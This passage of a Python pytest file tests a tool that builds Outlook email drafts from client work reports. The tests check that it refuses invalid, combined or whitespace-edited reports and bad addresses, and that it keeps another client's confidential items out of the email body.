    run, path = make_run(tmp_path, good_report(items=("git:flairstech:app:aaaaaaa",)), items=[ITEM, other])
    no_com_call(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, tmp_path / "r.html"))
    assert code == 1 and out == ""
    assert "the report is invalid" in err


def test_draft_refuses_combined(tmp_path, run_script, monkeypatch, capsys):
    save_draft_config()
    run, path = make_run(tmp_path, good_report(), mode="combined", name=None)
    html = rendered_html(run_script, run, path, tmp_path)
    no_com_call(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html, "--mailbox", "vigilix-mail"))
    assert code == 2 and out == ""
    assert "a combined report is the owner's alone" in err
    missing = tmp_path / "missing.html"
    code, out, err = run_draft(capsys, *draft_args(run, path, missing))
    assert code == 2 and out == ""
    assert "a combined report is the owner's alone" in err


@pytest.mark.parametrize("how", ["leading-whitespace", "indented-line"])
def test_draft_refuses_a_whitespace_change_normalization_keeps(tmp_path, run_script, monkeypatch, capsys, how):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    html = rendered_html(run_script, run, path, tmp_path)
    original = html.read_bytes().decode("utf-8")
    if how == "leading-whitespace":
        edited = "  \n" + original
    else:
        head, rest = original.split("\n", 1)
        edited = head + "\n    \n" + rest
    assert edited != original
    html.write_bytes(edited.encode("utf-8"))
    store = fake_outlook(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html, "--to", "m@v.com"))
    assert code == 1 and out == ""
    assert err.strip() == f"ERROR: {changed_message(html)}"
    assert store.items.added == []


def test_draft_lists_candidates(tmp_path, run_script, monkeypatch, capsys):
    save_draft_config(two_clients=True)
    second = Item(id="git:flairstech:app:aaaaaaa", kind="commit", start="2026-12-08T11:00:00+00:00", end=None,
                  client="flairstech", source="git", title="Other client work")
    report = good_report()
    report["clients"].append({"client": "flairstech", "level": "full", "hours_total": None, "sections": {
        "highlights": [{"text": "Fixed app", "items": [second.id], "tag": None, "link": None}]}})
    run, path = make_run(tmp_path, report, mode="audience", name="team",
                         levels={"vigilix": "full", "flairstech": "full"}, items=[ITEM, second])
    html = rendered_html(run_script, run, path, tmp_path)
    no_com_call(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html))
    assert code == 2 and out == ""
    assert "choose the mailbox for this draft with --mailbox:" in err
    assert "vigilix-mail  ahmed@vigilix.com  (vigilix)" in err
    assert "flairstech-mail  ahmed@flairstech.com  (flairstech)" in err


def test_draft_bad_address(tmp_path, monkeypatch, capsys):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    no_com_call(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, tmp_path / "r.html", "--to", "nope"))
    assert code == 2 and out == ""
    assert "'nope' is not an email address" in err
    code, _, err = run_draft(capsys, *draft_args(run, path, tmp_path / "r.html", "--to", "a@x.com", "--cc", "bad"))
    assert code == 2 and "'bad' is not an email address" in err


def test_draft_names_a_missing_package(tmp_path, monkeypatch, capsys):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    no_com_call(monkeypatch)
    monkeypatch.setitem(sys.modules, "markdown_it", None)
    monkeypatch.delitem(sys.modules, "ws.email", raising=False)
    monkeypatch.delitem(sys.modules, "ws.mdhtml", raising=False)
    code, out, err = run_draft(capsys, *draft_args(run, path, tmp_path / "r.html"))
    assert code == 1 and "markdown-it-py is not installed" in err


def test_other_clients_items_never_reach_the_body(tmp_path, run_script, monkeypatch, capsys):
    save_draft_config()
    secret = Item(id="git:flairstech:app:aaaaaaa", kind="commit", start="2026-12-08T11:00:00+00:00", end=None,
                  client="flairstech", source="git", title="Confidential flairstech roadmap")
    run, path = make_run(tmp_path, good_report(), mode="audience", name="team", items=[ITEM, secret])
    html = rendered_html(run_script, run, path, tmp_path)
    store = fake_outlook(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html))
    assert code == 0, err
    body = store.items.mail.HTMLBody
    assert "Shipped login" in body
    assert "Confidential" not in body and "flairstech" not in body.lower()
